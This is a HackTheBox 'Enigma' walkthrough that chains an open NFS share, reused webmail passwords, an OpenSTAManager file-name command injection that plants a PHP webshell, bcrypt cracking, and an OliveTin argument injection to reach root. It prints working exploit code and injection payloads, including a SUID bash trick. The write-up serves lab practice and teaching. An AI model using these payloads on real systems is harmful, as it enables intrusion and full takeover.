# Synopsis

**Enigma** is an Easy difficulty Linux machine on HackTheBox that simulates a realistic corporate environment. The attack chain begins with an NFS share exposed without authentication, containing an employee onboarding PDF with plaintext webmail credentials. These credentials grant access to the Roundcube webmail server (`mail001.enigma.htb`) running Dovecot, where password reuse and reading through the mailbox reveal a third subdomain along with admin credentials for OpenSTAManager. This application is vulnerable to an OS command injection through P7M file processing ([CVE-2025-69212](https://github.com/advisories/GHSA-25fp-8w8p-mx36)), which allows uploading a webshell and achieving remote code execution. Once inside, database credentials extracted from the configuration files lead to a bcrypt hash that, once cracked, grants local access as user `haris`. Privilege escalation is achieved by abusing OliveTin, a web-based command runner owned by root, vulnerable to **[CVE-2026-27626](https://raw.githubusercontent.com/XiaomingX/data-cve-poc-py-v1/refs/heads/main/2026/CVE-2026-27626/CVE-2026.27626.py)** (CVSS 9.9), via single-quote injection in the `db_pass` argument (of type `password`, which OliveTin's validation fails to sanitize) sent to the gRPC-Web API, leaking the root flag in the JSON response.

### Skills Required

- Port and service enumeration (Nmap)
- Web enumeration and subdomain/vhost discovery
- Handling mail services (IMAP/POP3)

### Skills Learned

- Mounting and enumerating exposed NFS shares
- Credential reuse across services
- Exploiting command injection in OpenSTAManager's P7M file processing ([CVE-2025-69212](https://github.com/advisories/GHSA-25fp-8w8p-mx36))
- Extracting credentials from web application configuration files
- Cracking bcrypt hashes
- Privilege escalation via command injection in OliveTin through its gRPC-Web API ([CVE-2026-27626](https://raw.githubusercontent.com/XiaomingX/data-cve-poc-py-v1/refs/heads/main/2026/CVE-2026-27626/CVE-2026.27626.py))

## Enumeration

Starting to enumerate the box with the `nmap` tool.

```shell
sudo nmap -p- --open --min-rate 5000 -sS -Pn -sCV -n --disable-arp-ping --source-port 53 -oA target $ip
```

![Nmap Enumeration](writeups/htb/src/enigma/Enigma_enumeration_nmap_scan.png)

Nmap detects multiple open TCP ports:

|Port|Service|Version|Notes|
|---|---|---|---|
|22|SSH|OpenSSH 9.6p1 Ubuntu|No known CVEs|
|80|HTTP|nginx 1.24.0|Redirects → `http://enigma.htb/`|
|110|POP3|Dovecot pop3d|Supports STLS|
|111|RPCbind|2-4|Exposes RPC services (NFS, mountd, nlockmgr...)|
|143|IMAP|Dovecot imapd|Supports STARTTLS|
|993|IMAPS|Dovecot imapd (SSL)|-|
|995|POP3S|Dovecot pop3d (SSL)|-|
|2049|NFS|nfs_acl 3 (RPC #100227)|Mountable NFS service|

What stands out most is the `111/rpcbind` + `2049/nfs` combination, together with several high ports (`mountd`, `nlockmgr`, `status`) reported by nmap's `rpcinfo` script. This tells me the machine exposes an **NFS** server with exports potentially mountable from outside. Additionally, the TLS certificate on the mail services (POP3S/IMAPS) confirms the existence of a domain `enigma.htb`, so for the rest of the vhost access I simply sent the correct `Host` header directly to the IP, without needing to touch `/etc/hosts`.

### NFS export enumeration

Before blindly trying to mount anything, I enumerated the available exports with `showmount`, relying on the `mountd` information nmap had already revealed:

```shell
showmount -e $ip
# Export list for 10.129.19.231:
# /srv/nfs/onboarding *
```

With the path confirmed, I mounted the share locally:

```shell
mkdir -p /tmp/enigma_nfs
mount -t nfs $ip:/srv/nfs/onboarding /tmp/enigma_nfs -o nolock
ls -la /tmp/enigma_nfs
```

![Nfs Mount](writeups/htb/src/enigma/Enigma_nfs_mount.png)

Inside the share I found a single file: `New_Employee_Access.pdf`. The file is read-only, but its content turned out to be the key to the entire initial access.

### Extracting credentials from the PDF

In the work environment there was no way to install `pdftotext` or equivalent tools, so I chose to manually extract the PDF's text streams using a minimal Python parser with the standard `zlib` library (PDFs compress their streams with Flate/zlib, so it's enough to locate the `stream ... endstream` objects and decompress them).

```shell
xdg-open *.pdf
```

```python
import re, zlib

data = open('New_Employee_Access.pdf', 'rb').read()
for m in re.finditer(rb'stream\r?\n(.*?)endstream', data, re.S):
    try:
        print(zlib.decompress(m.group(1)).decode(errors='ignore'))
    except Exception:
        pass
```

The result revealed onboarding credentials:

```
Username: kevin
Password: Enigma2024!
Service:  mail001.enigma.htb
```

![PDF Credentials](writeups/htb/src/enigma/Enigma_pdf_creds.png)

### Roundcube Webmail

The vhost `mail001.enigma.htb` hosts **Roundcube 1.6.10**. Logging in with `kevin / Enigma2024!` works both via IMAPS/POP3S and from the web interface.

Since the password `Enigma2024!` looked like a "default" onboarding password, I tried reusing it against other accounts on the mail domain, and also managed to gain access to **Sarah Burton**'s mailbox (`sarah / Enigma2024!`). Inside her inbox I found an internal IT email with credentials for another system:

```sh
openssl s_client -connect enigma.htb:995 -quiet << 'EOF'
USER kevin
PASS Enigma2024!
LIST
RETR 1
QUIT
EOF
```

![Openssl Client](writeups/htb/src/enigma/Enigma_openssl_client_user.png)

```shell
openssl s_client -connect enigma.htb:995 -quiet << 'EOF'
USER sarah
PASS Enigma2024!
LIST
RETR 1
QUIT
EOF
```

```
URL:      http://support_001.enigma.htb
Username: admin
Password: Ne3s4rtars78s
```

![Sarah Mail](writeups/htb/src/enigma/Enigma_roundcube_sarah_mail.png)

## OpenSTAManager – Command Injection

After authenticating with the previously obtained credentials, I identified that the vhost `support_001.enigma.htb` was running **OpenSTAManager 2.9.8**.

![Admin Panel OpenSTAManager](writeups/htb/src/enigma/Enigma_login_with_admin.png)

For this version there's a public vulnerability registered as **[CVE-2025-69212](https://github.com/advisories/GHSA-25fp-8w8p-mx36)**, which describes an arbitrary file upload in the module update functionality (`modules/aggiornamenti/upload_modules.php`), affecting **OpenSTAManager 2.10** and earlier versions. I reviewed the pattern described in the public advisory (authentication, generating a ZIP with a valid module descriptor alongside a PHP shell, and submitting it through the update mechanism) to understand the logic of the flaw, and manually rebuilt the exploit in Python instead of using third-party tools.

I generated a malicious ZIP abusing this, embedding a PHP webshell as a "side effect" of the filename:

```python
import zipfile, io

cmd = "cd files && echo '<?php system($_GET[\"c\"]); ?>' > SHELL.php"
malicious_filename = f'invoice.p7m";{cmd};echo ".p7m'

buf = io.BytesIO()
with zipfile.ZipFile(buf, 'w') as zf:
    zf.writestr(malicious_filename, b"DUMMY")

open('exploit.zip', 'wb').write(buf.getvalue())
```

I uploaded the ZIP, reusing the session authenticated as `admin`:

![Upload Exploit](writeups/htb/src/enigma/Enigma_openstamanager_upload.png)

This dropped the webshell at:

```
http://support_001.enigma.htb/files/SHELL.php?c=<command>
```

I confirmed command execution as `www-data`:

```shell
curl "http://support_001.enigma.htb/files/SHELL.php?c=id"
# uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

![WebShell Id](writeups/htb/src/enigma/Enigma_webshell_id.png)

I'm not going to walk through how to get a reverse shell, but that's what we have — if you don't know how, you can look it up.

![WWW-DATA Reverse Shell](writeups/htb/src/enigma/Enigma_rev_shell.png)

## Lateral movement | OpenSTAManager database credentials

With command execution as `www-data` and access in hand, I read the application's own configuration file:

```shell
cat /var/www/html/openstamanager/config.inc.php
```

```php
$db_username = 'brollin';
$db_password = 'Fri3nds@9099';
$db_name     = 'openstamanager';
```

![Password DBs](writeups/htb/src/enigma/Enigma_passwords_found.png)

### Dumping the zz_users table

```shell
mysql -ubrollin -p'Fri3nds@9099' -Dopenstamanager \
  -e 'SELECT username, password, email FROM zz_users;'
```

![Dump DB](writeups/htb/src/enigma/Enigma_mysql_users_dump.png)

Result:

| Username | Password                                                     |
| -------- | ------------------------------------------------------------ |
| admin    | $2y$10$rTJVUNyGGKPlhw2cFdf5AeDHVMhnIChddcHx2XxVLMQS2KsuSz4Pu |
| haris    | $2y$10$WHf1T79sxjsZongUKT2jGeexTkvihBQyCZeoYXmObiNphrsZDr6eC |

### Cracking haris's hash

The `haris` hash is a bcrypt (`$2y$10$...`), so I tested it against `rockyou.txt` with `john`:

```shell
john --wordlist=/usr/share/SecLists/Passwords/Leaked-Databases/rockyou.txt hashes.txt
# haris:bestfriends
```

![Cracking Hash](writeups/htb/src/enigma/Enigma_john_crack.png)

`haris` doesn't support password authentication over SSH (only `publickey`), but `su` worked perfectly fine from the `www-data` webshell:

```shell
su haris
cat /home/haris/user.txt
# uid=1000(haris) gid=1000(haris) ...
```

![User Flag](writeups/htb/src/enigma/Enigma_first_flag.png)

With this I gained access as **haris** and the first flag on the system.

## Privilege Escalation

Enumerating processes as `haris`, I identified that **OliveTin** runs as `root`:

```shell
ps aux | grep -i olivetin
# root  1520  /usr/local/bin/OliveTin
```

Its configuration, in `/etc/OliveTin/config.yaml`, confirmed the problem:

```yaml
listenAddressSingleHTTPFrontend: 127.0.0.1:1337
authRequireGuestsToLogin: false
defaultPermissions:
  view: true
  exec: true
  logs: true

actions:
  - title: Backup Database
    id: backup_database
    shell: "mysqldump -u {{ db_user }} -p'{{ db_pass }}' {{ db_name }} > /opt/backups/backup.sql"
    arguments:
      - name: db_user
      - name: db_pass
      - name: db_name
```

**Important note:** from the `www-data` webshell, port `127.0.0.1:1337` was unreachable (connections timed out). Only when operating as `haris` did the endpoint respond normally — likely due to AppArmor or network-namespace restrictions on the PHP-FPM worker.

```shell
curl -s http://127.0.0.1:1337/ | head
```

### Command injection via Connect-RPC

OliveTin exposes a Connect-RPC (gRPC-web) style API, which is vulnerable to [CVE-2026-27626](https://raw.githubusercontent.com/XiaomingX/data-cve-poc-py-v1/refs/heads/main/2026/CVE-2026-27626/CVE-2026.27626.py), a critical (CVSS 9.9) OS command injection vulnerability. The issue lies in the fact that the security function `checkShellArgumentSafety`, responsible for blocking dangerous argument types before interpolating them into the shell command, does not validate arguments of type `password`. Since the `db_pass` argument of the `backup_database` action is precisely of that type, it's possible to inject shell metacharacters (quotes, `;`, `#`) and break out of the context of `mysqldump -u {{ db_user }} -p'{{ db_pass }}' {{ db_name }}` to execute arbitrary commands with the privileges of the OliveTin process — in this case, root.

The relevant API method is:

```
POST /api/olivetin.api.v1.OliveTinApiService/StartActionAndWait
```

The `backup_database` action interpolates the `db_pass` argument inside single quotes in a `mysqldump -p'{{ db_pass }}'`, which allows closing the quote and injecting arbitrary commands, executed with root privileges.

```shell
curl -s -X POST \
  -H "Content-Type: application/json" \
  -H "Connect-Protocol-Version: 1" \
  -d "{
    \"actionId\":\"backup_database\",
    \"arguments\":[
      {\"name\":\"db_user\",\"value\":\"backup_svc\"},
      {\"name\":\"db_pass\",\"value\":\"x' ; cat /root/root.txt ; #\"},
      {\"name\":\"db_name\",\"value\":\"production\"}
    ]
  }" \
  http://127.0.0.1:1337/api/olivetin.api.v1.OliveTinApiService/StartActionAndWait | jq .
```

![Olivetin Injection](writeups/htb/src/enigma/Enigma_olivetin_injection.png)

The response, inside the `output` field, contained the `mysqldump` warning message followed by the content of the file read:

```
mysqldump: [Warning] Using a password on the command line interface can be insecure.
...
f42b9d8c7bcd951f4223d11134c1af37
```

### Interactive shell as root

With the injection confirmed, I replaced the read command to copy `bash` with SUID permissions into `/tmp` — another option would be to get a reverse shell to obtain an interactive session:

```shell
curl -s -X POST -H "Content-Type: application/json" -d "{
    \"actionId\":\"backup_database\",
    \"arguments\":[
      {\"name\":\"db_user\",\"value\":\"backup_svc\"},
      {\"name\":\"db_pass\",\"value\":\"x''' ; cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash; #\"},
      {\"name\":\"db_name\",\"value\":\"production\"}
    ]
  }" http://127.0.0.1:1337/api/olivetin.api.v1.OliveTinApiService/StartActionAndWait | jq .
```

![Root Shell](writeups/htb/src/enigma/Enigma_root_shell.png)

With this I obtained an interactive shell as `root`, which allowed me to read the admin flag and consider the machine complete.

```shell
cat /root/root.txt
f42b9d8c7bcd951f4223d11134c1af37
```

![Root Flag](writeups/htb/src/enigma/Enigma_root_flag.png)